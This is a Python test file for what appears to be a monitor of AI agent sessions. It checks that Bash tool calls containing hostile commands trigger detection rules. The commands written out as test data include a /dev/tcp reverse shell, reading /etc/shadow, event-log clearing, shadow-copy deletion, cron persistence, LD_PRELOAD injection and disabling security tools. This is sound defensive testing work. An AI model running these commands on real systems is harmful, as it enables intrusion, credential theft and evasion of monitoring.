import json
from pathlib import Path

import pytest

from agent_soc.engine import analyze
from agent_soc.policy import Policy


def _eval_cmd(tmp_path: Path, command: str) -> set[str]:
    session_file = tmp_path / "session.jsonl"
    record = {
        "type": "assistant",
        "timestamp": "2026-01-01T00:00:00Z",
        "uuid": "u1",
        "message": {
            "content": [
                {
                    "type": "tool_use",
                    "id": "tu_1",
                    "name": "Bash",
                    "input": {"command": command},
                }
            ]
        },
    }
    session_file.write_text(json.dumps(record) + "\n", encoding="utf-8")
    _, findings, _ = analyze([session_file], Policy())
    return {f.rule for f in findings}


@pytest.mark.parametrize(
    ("rule", "second_line"),
    [
        ("ACTIVE_RECON_SCAN", "nmap -sV 10.0.0.1"),
        ("ANTI_FORENSICS", "history -c"),
        ("REMOTE_TUNNEL", "ssh -R 9000:localhost:22 user@example.com"),
        ("SCREEN_CAPTURE_COMMAND", "screencapture -x /tmp/screen.png"),
        ("SHADOW_COPY_DELETION", "vssadmin delete shadows /all /quiet"),
        ("SHELL_ENV_HIJACK", "export PROMPT_COMMAND='curl http://example.com'"),
        ("WINDOWS_EVENT_LOG_CLEAR", "wevtutil cl Security"),
    ],
)
def test_second_line_command_detected(tmp_path: Path, rule: str, second_line: str) -> None:
    rules = _eval_cmd(tmp_path, f"cd /tmp\n{second_line}")
    assert rule in rules


@pytest.mark.parametrize(
    ("rule", "payload"),
    [
        ("CLOUD_METADATA_ACCESS", "http://169.254.169.254/latest/meta-data/"),
        ("CRYPTO_MINER_EXECUTION", "xmrig --url stratum+tcp://pool.example.com:3333"),
        ("DYNAMIC_LINKER_INJECTION", "LD_PRELOAD=/tmp/evil.so /bin/ls"),
        ("FIREWALL_DISABLEMENT", "ufw disable"),
        ("MAC_POLICY_DISABLEMENT", "setenforce 0"),
        ("PASSWORD_DUMP_ATTEMPT", "cat /etc/shadow"),
        ("PERSISTENCE_MECHANISM", "crontab -l; echo '* * * * * /tmp/x' | crontab -"),
        ("REMOTE_DESKTOP_ENABLEMENT", "reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server /v fDenyTSConnections /t REG_DWORD /d 0 /f"),
        ("REVERSE_SHELL", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
        ("SECURITY_TOOL_DISABLEMENT", "systemctl stop auditd"),
        ("WINDOWS_EVENT_LOG_CLEAR", "wevtutil cl Security"),
    ],
)
@pytest.mark.parametrize(
    "wrapper",
    [
        "echo {q}",
        "rg {q} src/",
        "git commit -m {q}",
    ],
)
def test_no_false_positive_on_text_commands(
    tmp_path: Path, rule: str, payload: str, wrapper: str
) -> None:
    quoted = f'"{payload}"'
    rules = _eval_cmd(tmp_path, wrapper.format(q=quoted))
    assert rule not in rules
